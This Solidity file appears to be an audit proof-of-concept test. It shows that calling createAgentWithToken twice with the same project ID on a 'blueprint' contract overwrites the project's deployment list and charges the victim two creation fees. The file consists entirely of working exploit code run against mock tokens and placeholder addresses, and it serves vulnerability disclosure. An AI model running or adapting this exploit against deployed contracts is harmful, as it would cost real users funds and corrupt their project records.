// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L03_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant FEE = 100 ether;

    function exploit() internal override {
        bytes32 pid = keccak256("project-l03");

        _setup();
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        bytes32 req1 = _create(VICTIM, pid, "https://a");
        (bool ok2, bytes32 req2) = _tryCreate(VICTIM, pid, "https://b");

        assertTrue(ok2, "second createAgentWithToken reverted; overwrite impossible");
        assertTrue(req1 != req2, "request IDs must differ");
        assertEq(mockToken.balanceOf(VICTIM), 800 ether, "victim should have paid two create fees");
        _assertOverwritten(pid, req2);
    }

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), FEE);

        mockToken.mint(VICTIM, 1000 ether);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _create(address user, bytes32 pid, string memory url) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(pid, "proposal", address(0), url, address(mockToken));
    }

    function _tryCreate(address user, bytes32 pid, string memory url) private returns (bool, bytes32) {
        vm.prank(user);
        (bool ok, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                "proposal",
                address(0),
                url,
                address(mockToken)
            )
        );
        if (!ok) return (false, bytes32(0));
        return (true, abi.decode(ret, (bytes32)));
    }

    function _assertOverwritten(bytes32 pid, bytes32 req2) private {
        (,, bytes32[] memory list) = blueprint.getProjectInfo(pid);
        assertEq(list.length, 1, "project should have one deployment id");
        assertEq(list[0], req2, "project deployment list overwritten by second request");
    }
}
